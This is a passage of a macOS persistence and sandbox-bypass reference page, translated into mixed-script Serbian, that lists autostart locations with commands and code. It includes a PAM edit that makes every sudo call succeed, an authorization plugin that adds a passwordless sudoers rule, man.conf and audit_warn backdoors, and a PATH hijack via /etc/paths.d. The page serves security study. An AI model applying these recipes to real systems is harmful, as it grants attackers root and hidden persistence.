/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -dump | grep -A3 "scheme:"
```

Na istraživačkom Mac računaru sa macOS-om 26.5.2 nije registrovana nijedna aplikacija niti je promenjena ikakva postavka rukovaoca. Da biste testirali stvarnog rukovaoca, upotrebite jednokratni korisnički nalog, registrujte aplikaciju koja samo označava pokretanje i ima jedinstvenu šemu, pozovite njenu URL adresu, a zatim uklonite aplikaciju i njenu registraciju.

Za detaljno istraživanje nabrajanja i zloupotrebe rukovalaca ekstenzija datoteka i URL šema, pogledajte:

{{#ref}}
macos-security-and-privilege-escalation/macos-file-extension-apps.md
{{#endref}}

<a id="python-startup-files-pth--usercustomize--sitecustomize"></a>

### <span class="translation-source-anchor" id="python-startup-files-pth--start--usercustomize--sitecustomize"></span>Datoteke za pokretanje Pythona (`.pth` / `.start` / `usercustomize` / `sitecustomize`)

Opis: [https://docs.python.org/3/library/site.html](https://docs.python.org/3/library/site.html)<sup>[[56]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Pokreće se kada se pokrene odgovarajući Python interpreter sa omogućenim tim direktorijumom site; okidač nije univerzalan za sva virtuelna okruženja, verzije Pythona ni oznake za pokretanje
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)
  - Pokreće se sa privilegijama/TCC ovlašćenjima procesa koji je pokrenuo interpreter

#### <span class="translation-source-anchor" id="location-30"></span>Lokacija

- **`$(python3 -m site --user-site)/*.pth`** (macOS верзије са framework-ом: `~/Library/Python/<X.Y>/lib/python/site-packages/`)
  - Нису потребна root овлашћења (може да се уписује као корисник)
  - **Окидач**: покретање те верзије Python-а са омогућеном корисничком локацијом; модул `site` обрађује датотеке `.pth` у активним локацијама за site пакете
- **`<site-packages>/*.start`** (Python 3.15+; кориснички или интерпретерски директоријум site)
  - **Окидач**: покретање интерпретера који обухвата директоријум и учитава `site`.<sup>[[58]](#references)[[59]](#references)</sup>
- **`<user-site>/usercustomize.py`**
  - Нису потребна root овлашћења
  - **Окидач**: покретање са омогућеном корисничком локацијом (аутоматски увози модул `site`)
- **`<prefix>/site-packages/sitecustomize.py`** (нпр. `/opt/homebrew/lib/python3.13/site-packages/` или системске путање)
  - У зависности од локације интерпретера, могу бити потребна root/администраторска овлашћења
  - **Окидач**: покретање интерпретера који обухвата тај директоријум site

#### <span class="translation-source-anchor" id="description--exploitation-22"></span>Опис и експлоатација

При покретању, Python обично увози `site` и претражује активне директоријуме `site-packages` у потрази за датотекама `.pth`. Осим додавања путања, ред у датотеци `.pth` који почиње са `import ` извршава Python код чак и ако се наведени модул никада не користи на други начин. Python такође покушава да увезе `sitecustomize` и, **када је корисничка локација омогућена**, `usercustomize`.<sup>[[56]](#references)</sup> Окидач је касније покретање интерпретера који види измењени директоријум. `-S` онемогућава обраду модула `site`; `-s`, `-I` или `PYTHONNOUSERSITE` онемогућавају варијанте за **корисничку локацију** . `-I` углавном не онемогућава глобални `sitecustomize`. Виртуелна окружења такође могу да искључе корисничку локацију. Проверите `python3 -m site` за конкретан интерпретер.

У верзији **Python 3.15 и новијим**, директоријум site може да садржи и `<name>.start` са улазном тачком `pkg.mod:callable`. Модул site увози тај модул и позива функцију без аргумената при покретању интерпретера, чак и ако апликација никада не увози пакет. На пример, датотека `foo.start` која садржи `foo.submod:initialize` позива `foo.submod.initialize()` пре корисничког кода. Пакет или актер који може да уписује у активни директоријум site може да искористи овај пут при покретању; он није ограничен на macOS. Када су `foo.start` и `foo.pth` истовремено присутни, Python 3.15+ прескаче import редове из `.pth` у корист уноса у `.start`, док старији интерпретери занемарују `.start` и настављају да извршавају ред из `.pth`. Ова разлика између верзија важна је при тестирању wheel-а на различитим интерпретерима.<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

Следећи PoC је покренут на macOS 26.5.2. `PYTHONUSERBASE` премешта корисничку локацију у привремени директоријум за овај тест; стварна корисничка локација није измењена:

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Појавила су се оба маркера. Поновљени тест са `-s`, `-I` или `-S` спречио је појављивање оба маркера за **корисничку локацију** у овом тесту. `sitecustomize` у глобалном директоријуму site није тестиран.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Zaobilaženje root sandboxa

> [!TIP]
> Ovde možete pronaći početne lokacije korisne za **zaobilaženje sandboxa** , koje omogućavaju da jednostavno izvršite nešto tako što ćete **upisati to u datoteku** kao **root** i/ili uz neke druge **neobične uslove.**

### <span class="translation-source-anchor" id="periodic"></span>Periodično

> [!CAUTION]
> **Istorijski mehanizam:** Na testnoj mašini sa macOS 26.5.2 nema `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic` ni pokretačkih demona `com.apple.periodic-*`. Nemojte pretpostaviti da će kreiranje direktorijuma `/etc/periodic` na aktuelnom sistemu zakazati njegovo izvršavanje. Pre korišćenja primera u nastavku proverite da li postoje i komanda i omogućen planer na ciljnom izdanju.

Opis: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [🟠](https://emojipedia.org/large-orange-circle)
  - Ali morate biti root
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Lokacija

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Potreban root
  - **Okidač**: Kada dođe vreme
- `/etc/daily.local`, `/etc/weekly.local` ili `/etc/monthly.local`
  - Potreban root
  - **Okidač**: Kada dođe vreme

#### <span class="translation-source-anchor" id="description--exploitation-23"></span>Opis i eksploatacija

Na starijim izdanjima, periodične skripte (**`/etc/periodic`**) pokretali su **launch demoni** u direktorijumu `/System/Library/LaunchDaemons/com.apple.periodic*`. Od macOS Big Sur 11.5, periodični pokretač izvršavao je skripte u periodičnim direktorijumima kao **vlasnik svake datoteke**, čime je zatvoren raniji put za eskalaciju privilegija.<sup>[[27]](#references)</sup> Komande i spiskovi direktorijuma u nastavku predstavljaju istorijski izlaz, a ne rezultat testiranja na macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

Postoje i druge periodične skripte koje će se izvršavati, a navedene su u **`/etc/defaults/periodic.conf`**:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Na starijim sistemima na kojima su `periodic` i njegovi pokretački demoni bili instalirani i omogućeni, `/etc/daily.local`, `/etc/weekly.local` i `/etc/monthly.local` predstavljali su dodatne putanje izvršavanja. Bezbedna provera samo za čitanje:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> Pravilo zasnovano na vlasništvu odnosilo se na skripte direktno u periodičnim direktorijumima. Istorijski omotač `999.local` koristio je naredbu source za učitavanje datoteka `/etc/daily.local`, `/etc/weekly.local` ili `/etc/monthly.local` bez iste provere vlasništva; kada se planer pokretao kao root, te lokalne datoteke izvršavale su se kao root. Ова разлика и промена у Big Sur 11.5 документоване су у [оригиналном истраживању](https://theevilbit.github.io/beyond/beyond_0019/). Не треба претпоставити да је било која од ових путања активна када `periodic` није присутан.

### PAM

Опис: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Опис: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Али морате имати root приступ
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Локација

- Root приступ је увек потребан

#### <span class="translation-source-anchor" id="description--exploitation-24"></span>Опис и експлоатација

Пошто је PAM више усмерен на **постојаност** и злонамерни софтвер него на лако извршавање унутар macOS-а, овај блог неће дати детаљно објашњење, **прочитајте описе да бисте боље разумели ову технику**.<sup>[[28]](#references)</sup>

Проверите PAM модуле командом:

```bash
ls -l /etc/pam.d
```

Техника постојаности/ескалације привилегија која злоупотребљава PAM може се применити једноставном изменом модула /etc/pam.d/sudo и додавањем следеће линије на почетак:

```bash
auth       sufficient     pam_permit.so
```

Тако ће **изгледати** отприлике овако:

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

Зато ће сваки покушај коришћења **`sudo` бити успешан**.

> [!CAUTION]
> Имајте на уму да је овај директоријум заштићен механизмом TCC, па је врло вероватно да ће корисник добити упит за приступ.

Још један добар пример је su, где можете видети да је PAM модулима могуће проследити и параметре (а и ову датотеку можете компромитовати):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Додаци за ауторизацију

Опис: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Опис: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Али морате имати root приступ и додати додатну конфигурацију
- Заобилажење TCC-а: ???

#### <span class="translation-source-anchor" id="location-33"></span>Локација

- `/Library/Security/SecurityAgentPlugins/`
  - Потребан је root приступ
  - Такође је потребно подесити базу података за ауторизацију да користи додатак

#### <span class="translation-source-anchor" id="description--exploitation-25"></span>Опис и експлоатација

Можете да направите додатак за ауторизацију који ће се покретати када се корисник пријави, како би се одржала постојаност. За више информација о томе како да направите такав додатак, погледајте претходне анализе (и будите опрезни: лоше написан додатак може да вам онемогући приступ, па ћете морати да очистите Mac из режима за опоравак).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Преместите** пакет на локацију са које ће бити учитан:

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

На крају додајте **правило** за учитавање овог додатка:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** ће обавестити оквир за ауторизацију да треба да **позове спољни механизам за ауторизацију**. Поред тога, **`privileged`** ће омогућити да се покреће са root привилегијама.

Покрените га помоћу:

```bash
security authorize com.asdf.asdf
```

Након тога, **група staff би требало да има приступ преко sudo-а** (проверите у `/etc/sudoers`).

### Man.conf

Анализа: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Али морате имати root приступ, а корисник мора да користи man
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Локација

- **`/private/etc/man.conf`**
  - Потребан је root приступ
  - **`/private/etc/man.conf`**: сваки пут када се користи man

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Опис и експлоатација

Конфигурациона датотека **`/private/etc/man.conf`** одређује бинарну датотеку или скрипту која се користи при отварању man документације. Зато се путања до извршне датотеке може изменити тако да се сваки пут када корисник помоћу man-а чита документацију покрене backdoor.<sup>[[31]](#references)</sup>

На пример, поставите у **`/private/etc/man.conf`**:

```
MANPAGER /tmp/view
```

Затим направите `/tmp/view` овако:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Анализа**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Ali morate biti root korisnik, a Apache mora biti pokrenut
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)
  - Httpd nema ovlašćenja

#### <span class="translation-source-anchor" id="location-35"></span>Lokacija

- **`/etc/apache2/httpd.conf`**
  - Potrebna su root ovlašćenja
  - Okidač: kada se pokrene Apache2

#### <span class="translation-source-anchor" id="description--exploit-4"></span>Opis i iskorišćavanje

Možete navesti u `/etc/apache2/httpd.conf` da učita modul tako što ćete dodati red poput sledećeg:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

Na ovaj način Apache će učitati vaš kompajlirani modul. Jedino je potrebno da ga **potpišete važećim Apple sertifikatom** ili da **dodate novi pouzdani sertifikat** u sistem i **potpišete ga** njime.

Zatim, ako je potrebno, da biste se uverili da će se server pokrenuti, možete da izvršite:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Primer koda za Dylb:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### <span class="translation-source-anchor" id="bsm-audit-framework"></span>Okvir za BSM reviziju

Opis: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [🟠](https://emojipedia.org/large-orange-circle)
  - Ali morate biti root korisnik, auditd mora biti pokrenut i mora doći do upozorenja
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Lokacija

- **`/etc/security/audit_warn`**
  - Potrebna su root ovlašćenja
  - **Okidač**: kada auditd detektuje upozorenje

#### <span class="translation-source-anchor" id="description--exploit-5"></span>Opis i iskorišćavanje

Kad god auditd detektuje upozorenje, skripta **`/etc/security/audit_warn`** se **izvršava**. Zato možete da dodate svoj payload u nju.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Možete izazvati upozorenje pomoću `sudo audit -n`.

### <span class="translation-source-anchor" id="startup-items"></span>Stavke pri pokretanju

> [!CAUTION] > **Ovo je zastarelo, tako da u tim direktorijumima ne bi trebalo ništa da se pronađe.**

**StartupItem** је директоријум који треба да се налази у једној од следећих локација: `/Library/StartupItems/` или `/System/Library/StartupItems/`. Када се овај директоријум направи, мора да садржи две одређене датотеке:

1. **rc скрипта**: Скрипта љуске која се извршава при покретању.
2. **plist датотека**, под називом `StartupParameters.plist`, која садржи различита подешавања конфигурације.

Проверите да ли су и rc скрипта и датотека `StartupParameters.plist` правилно смештене у директоријум **StartupItem** , како би их поступак покретања препознао и користио.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Не могу да пронађем ову компоненту у свом macOS-у; за више информација погледајте текст о њој

Текст о њој: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Компанија Apple је увела **emond** , механизам за евидентирање који делује недовршено или можда напуштено, али му се и даље може приступити. Иако није нарочито корисна администраторима Mac рачунара, овај неупадљиви сервис би могао да послужи актерима претњи као неприметан начин за одржавање приступа, који већина macOS администратора вероватно не би приметила.<sup>[[34]](#references)</sup>

Онима који знају за његово постојање лако је да открију злонамерну употребу **emond** -а. LaunchDaemon система за овај сервис тражи скрипте за извршавање у једном директоријуму. То можете да проверите помоћу следеће команде:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Текст о њој: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Локација

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Потребна су root овлашћења
  - **Окидач**: уз XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Опис и експлоатација

XQuartz се **више не инсталира у macOS**, па за више информација погледајте текст о њему.<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> Инсталирање kext-а је толико компликовано, чак и са root овлашћењима, да се не сматра практичном техником за излазак из sandbox-а или одржавање приступа, осим ако немате експлоатацију.

#### <span class="translation-source-anchor" id="location-38"></span>Локација

Да би се KEXT инсталирао као ставка за покретање, мора бити **инсталиран на једној од следећих локација**:

- `/System/Library/Extensions`
  - KEXT датотеке уграђене у оперативни систем OS X.
- `/Library/Extensions`
  - KEXT датотеке које инсталира софтвер независних произвођача

Тренутно учитане kext датотеке можете да излистате помоћу:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

За више информација о [**екстензијама кернела, погледајте овај одељак**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Опис: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Локација

- **`/usr/local/bin/amstoold`**
  - Потребан је root приступ

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Опис и експлоатација

Очигледно је `plist` датотека из `/System/Library/LaunchAgents/com.apple.amstoold.plist` користила ову бинарну датотеку уз излагање XPC сервиса... Ствар је у томе што бинарна датотека није постојала, па сте могли да поставите нешто на то место, а када би се позвао XPC сервис, позвала би се ваша бинарна датотека.<sup>[[35]](#references)</sup>

Више не могу да пронађем ово у свом macOS-у.

### ~~xsanctl~~

Опис: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Локација

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Потребан је root приступ
  - **Окидач**: Када се услуга покрене (ретко)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Опис и експлоатација

Очигледно се ова скрипта не покреће често, а нисам успео ни да је пронађем у свом macOS-у, па погледајте опис ако желите више информација.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Ово не ради у модерним верзијама macOS-а**

Овде је такође могуће поставити **команде које ће се извршити при покретању.** Пример редовне rc.common скрипте:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>Задаци при покретању помоћу launchd-а

Опис: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Корисно за заобилажење sandbox-а: [🔴](https://emojipedia.org/large-red-circle) (потребан је root приступ)
- Потребан је root приступ, као и или **заобилажење SIP-а** или дозвола **`kTCCServiceSystemPolicySysAdminFiles`**/Пун приступ диску, у зависности од путање

#### <span class="translation-source-anchor" id="location-41"></span>Локација

`launchd` уграђује plist у одељак **`__TEXT,__config`** , који описује ране „задатке при покретању“. Неколико референтних скрипти/бинарних датотека које **не** постоје подразумевано могу да креирају нападачи:

- Skup za zaobilaženje SIP-a: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- TCC/FDA skup: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` postoji unapred samo u Sequoia+)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Opis i eksploatacija

Izbacite ugrađenu tabelu zadataka da biste videli koje će datoteke `launchd` pokrenuti i koji su ključevi podržani (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Kreiranje jedne od navedenih datoteka (npr. `/etc/rc.server`) navodi `launchd` da je izvrši pri sledećem ponovnom pokretanju (korisničkog prostora). Najkorisnije stavke su zaštićene SIP-om ili zahtevaju TCC SysAdminFiles/Pun pristup disku, pa je ovo tehnika na nivou root-a koja se aktivira ponovnim pokretanjem.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Opis: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

Zadatak pokretanja `rc.trampoline` izvršava **platformsku binarnu datoteku (potpisanu od strane Apple-a)** pohranjenu u NVRAM promenljivoj `apple-trusted-trampoline` pri pokretanju, ali **samo kada je postavljen boot-arg `rc.trampoline=1` i SIP onemogućen** (uz ograničenje veličine od oko 390&nbsp;KB i zahtev da se brzo blokira/vrati). Pošto zahteva **root + onemogućen SIP + Apple-potpisan sadržaj**, u praksi je gotovo neupotrebljivo za trajno održavanje pristupa i ovde je navedeno samo radi potpunosti.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths i /etc/paths.d (otimanje PATH-a)

- Korisno za zaobilaženje sandbox-a: [🔴](https://emojipedia.org/large-red-circle) (za upis je potreban root)
- Potreban je root

#### <span class="translation-source-anchor" id="location-42"></span>Lokacija

- **`/etc/paths`** i **`/etc/paths.d/*`** — čita ih **`path_helper`** (poziva se iz `/etc/zprofile`) da bi pri prijavi sastavio podrazumevani `PATH`.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Opis i eksploatacija

Obe su u vlasništvu root-a. Dodavanje direktorijuma pod kontrolom napadača na početak (izmenom `/etc/paths` ili dodavanjem datoteke u `/etc/paths.d/`) stavlja taj direktorijum na početak `PATH`-a u svakoj novoj ljusci za prijavu, pa zlonamerna binarna datoteka nazvana kao uobičajena komanda (`ls`, `git`, …) **zasenjuje** pravu i pokreće se sledeći put kada je žrtva pozove.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>Zaobilaženje SIP-a pomoću storagekitd (CVE-2024-44243)

Opis: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Korisno za zaobilaženje sandbox-a: [🔴](https://emojipedia.org/large-red-circle) (potreban je root)
- Potreban je root; rezultat **zaobilazi SIP**. Pogođeni macOS **15.0–15.1**, ispravljeno u **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Lokacija

- Postavite paket datotečnog sistema u **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Opis i iskorišćavanje

`storagekitd` ima pravo **`com.apple.rootless.install.heritable`** i pokretao je binarne datoteke paketa datotečnog sistema sa tom mogućnošću zaobilaženja SIP-a, koja se **nasleđivala**. Postavljanjem zlonamernog paketa datotečnog sistema, napadač bi mogao da pokrene kod uz zaobilaženje SIP-a kako bi instalirao **trajna proširenja jezgra** ili pisao u SIP-om zaštićene direktorijume `LaunchDaemon` — postojanost koja nadživljava i nadjačava uobičajene zaštite.<sup>[[46]](#references)</sup> Apple je to ispravio u macOS Sequoia 15.2.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>sudo dodaci (/etc/sudo.conf)

Opis: [O pisanju sudo dodataka (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Korisno za zaobilaženje peskovnika: [🔴](https://emojipedia.org/large-red-circle) (za pisanje u `/etc/sudo.conf` potreban je root)
- Za instalaciju je potreban root; dodatak se zatim pokreće u okviru **svakog poziva komande `sudo`** (u kontekstu setuid-root)

#### <span class="translation-source-anchor" id="location-44"></span>Lokacija

